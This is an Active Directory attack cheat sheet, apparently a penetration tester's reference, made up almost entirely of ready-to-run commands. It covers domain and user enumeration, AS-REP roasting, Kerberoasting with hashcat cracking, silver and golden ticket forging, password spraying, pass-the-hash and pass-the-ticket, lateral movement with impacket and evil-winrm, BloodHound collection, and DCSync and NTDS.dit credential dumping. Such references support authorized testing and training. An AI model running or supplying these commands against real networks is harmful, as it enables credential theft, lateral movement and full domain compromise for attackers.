# Active Directory Attacks

## Domain Enumeration

### LDAP
```bash
# Anonymous bind
ldapsearch -x -H ldap://<DC> -s base namingcontexts
ldapsearch -x -H ldap://<DC> -b "DC=domain,DC=local"

# With creds
ldapsearch -x -H ldap://<DC> -D "user@domain.local" -w 'pass' -b "DC=domain,DC=local"

# Users
ldapsearch -x -H ldap://<DC> -b "DC=domain,DC=local" "(objectClass=user)" sAMAccountName description memberOf

# Computers
ldapsearch -x -H ldap://<DC> -b "DC=domain,DC=local" "(objectClass=computer)" cn operatingSystem
```

### RPC
```bash
rpcclient -U '' -N <DC>
  enumdomusers
  enumdomgroups
  querydispinfo
  queryuser <RID>
  lookupnames administrator
```

### SMB
```bash
crackmapexec smb <DC>
crackmapexec smb <DC> --shares
crackmapexec smb <DC> --users
crackmapexec smb <DC> --pass-pol
enum4linux -a <DC>
```

## User Enumeration

### Kerbrute
```bash
kerbrute userenum -d <DOMAIN> --dc <DC> userlist.txt
```

### RID Cycling
```bash
crackmapexec smb <DC> -u '' -p '' --rid-brute
```

## Kerberos Attacks

### AS-REP Roasting
```bash
# Find users without preauth
GetNPUsers.py <DOMAIN>/ -no-pass -usersfile users.txt -dc-ip <DC> -format hashcat

# Crack
hashcat -m 18200 asrep.txt wordlist.txt
```

### Kerberoasting
```bash
# Request TGS tickets
GetUserSPNs.py <DOMAIN>/<USER>:<PASS> -dc-ip <DC> -request -outputfile kerberoast.txt

# Crack
hashcat -m 13100 kerberoast.txt wordlist.txt
```

### Silver Ticket
```bash
# Need: service hash, domain SID, target SPN
ticketer.py -nthash <NTLM> -domain-sid <SID> -domain <DOMAIN> -spn <SPN> <USER>
export KRB5CCNAME=<USER>.ccache
```

### Golden Ticket
```bash
# Need: krbtgt hash, domain SID
ticketer.py -nthash <KRBTGT_HASH> -domain-sid <SID> -domain <DOMAIN> administrator
export KRB5CCNAME=administrator.ccache
```

## Credential Attacks

### Password Spraying
```bash
crackmapexec smb <DC> -u users.txt -p 'Season2024!' -d <DOMAIN>
# Mind lockout policies!
```

### Pass-the-Hash
```bash
crackmapexec smb <TARGET> -u <USER> -H <HASH>
evil-winrm -i <TARGET> -u <USER> -H <HASH>
impacket-psexec <DOMAIN>/<USER>@<TARGET> -hashes :<HASH>
impacket-wmiexec <DOMAIN>/<USER>@<TARGET> -hashes :<HASH>
```

### Pass-the-Ticket
```bash
export KRB5CCNAME=ticket.ccache
impacket-psexec -k -no-pass <DOMAIN>/<USER>@<TARGET>
```

## Lateral Movement

### PSExec
```bash
impacket-psexec <DOMAIN>/<USER>:<PASS>@<TARGET>
```

### WMIExec
```bash
impacket-wmiexec <DOMAIN>/<USER>:<PASS>@<TARGET>
```

### Evil-WinRM
```bash
evil-winrm -i <TARGET> -u <USER> -p <PASS>
```

### SMBExec
```bash
impacket-smbexec <DOMAIN>/<USER>:<PASS>@<TARGET>
```

## BloodHound
```bash
# Collection
bloodhound-python -d <DOMAIN> -u <USER> -p <PASS> -dc <DC> -c All

# Alternative
sharphound.exe -c All -d <DOMAIN>
```

## Domain Controller Compromise

### DCSync
```bash
# Need: Replicating Directory Changes permissions
secretsdump.py <DOMAIN>/<USER>:<PASS>@<DC>
```

### NTDS.dit Extraction
```bash
# Volume Shadow Copy
secretsdump.py <DOMAIN>/<ADMIN>:<PASS>@<DC> -just-dc
```
